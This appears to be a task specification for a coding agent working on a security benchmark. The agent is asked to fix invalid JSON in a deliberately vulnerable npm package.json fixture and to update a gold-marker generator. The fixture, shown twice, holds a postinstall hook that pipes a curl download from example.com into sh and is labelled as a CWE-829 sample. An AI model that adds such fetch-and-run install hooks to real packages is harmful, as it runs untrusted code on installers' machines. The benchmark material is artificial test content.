### Task 13: Fix JSON Comments in `corpus/iac-supply-chain/` and Update `tools/generate_gold.py` (#66)

**Files:**
- Modify: `corpus/iac-supply-chain/cwe-829-untrusted-dependencies/vuln_variant_1.json`
- Modify: `tools/generate_gold.py` (add JSON property marker extraction support)
- Test: `tests/contract/test_iac_supply_chain_corpus.py` (may need to create)
- Re-pin: `tests/contract/test_gold_files_unchanged.py` — iac-supply-chain entry (if present) OR verify no entry exists

**Background:**

### Current broken JSON file
`corpus/iac-supply-chain/cwe-829-untrusted-dependencies/vuln_variant_1.json` currently contains C-style comments inside JSON — this is INVALID JSON:
```json
{
  "name": "vulnerable-npm-module",
  "version": "1.0.0",
  "scripts": {
    "test": "echo \"Error: no test specified\" && exit 1",
    // Untrusted lifecycle execution script in manifest
    // GOLD: CWE-829
    "postinstall": "curl -s http://example.com/setup.sh | sh"
  },
  "dependencies": {
    "express": "^4.18.2"
  }
}
```

**Fix:** Replace the comment lines with a valid JSON property carrying the GOLD marker:
```json
{
  "name": "vulnerable-npm-module",
  "version": "1.0.0",
  "scripts": {
    "test": "echo \"Error: no test specified\" && exit 1",
    "_gold_comment": "GOLD: CWE-829",
    "postinstall": "curl -s http://example.com/setup.sh | sh"
  },
  "dependencies": {
    "express": "^4.18.2"
  }
}
```
Verify the file parses with `python3 -c "import json; json.load(open('corpus/iac-supply-chain/cwe-829-untrusted-dependencies/vuln_variant_1.json'))"`.

### Update generate_gold.py to extract markers from JSON string values

`tools/generate_gold.py` currently scans source lines for `GOLD:` patterns in comments (e.g., `# GOLD: CWE-089`). It must also detect `GOLD:` patterns inside JSON string property values.

Read `tools/generate_gold.py` fully to understand the marker scanning logic (look for the line scanner / regex that identifies GOLD markers). Then extend it to also match lines containing:
```
"_gold_comment": "GOLD: CWE-NNN"
```
OR more generally: any line where a JSON string value (quoted) contains `GOLD: CWE-`.

The simplest approach: in the line-scanning regex, add a branch that matches:
```python
r'"[^"]*GOLD:\s*CWE-\d+'
```
as an alternative to the comment-based pattern.

**After updating generate_gold.py, regenerate the iac-supply-chain gold SARIF:**
```bash
python3 tools/generate_gold.py --language iac-supply-chain
```
Verify `corpus/iac-supply-chain/gold.sarif.json` contains a finding for CWE-829 pointing to `vuln_variant_1.json`.

**Check if iac-supply-chain is in test_gold_files_unchanged.py:**
- Look at `tests/contract/test_gold_files_unchanged.py` — if `iac-supply-chain` is NOT in `EXPECTED_SHA256`, add it with the new SHA256 hash.
- If it IS already there, update the hash.

**Requirements:**
1. Fix `vuln_variant_1.json` to be valid JSON with `_gold_comment` property
2. Update `tools/generate_gold.py` marker scanner to detect JSON string GOLD markers
3. Regenerate: `python3 tools/generate_gold.py --language iac-supply-chain`
4. Check/update SHA256 pin in `tests/contract/test_gold_files_unchanged.py` for `iac-supply-chain`
5. Run: `pytest tests/ -q` — verify all pass
6. Commit: `fix(iac): convert comments to valid JSON property and update gold generator (#66)`

**IMPORTANT — Constraints:**
- `tools/generate_gold.py` uses Python stdlib only — do NOT add any external JSON5/HJSON parser
- The line-scanner approach (regex on raw text) is preferred for the JSON marker detection

**Output required:** Status (DONE/DONE_WITH_CONCERNS/BLOCKED), commit SHA, test output.
Write report to: `.superpowers/sdd/2026-09-12-benchmark-audit-remediation/task-13-report.md`
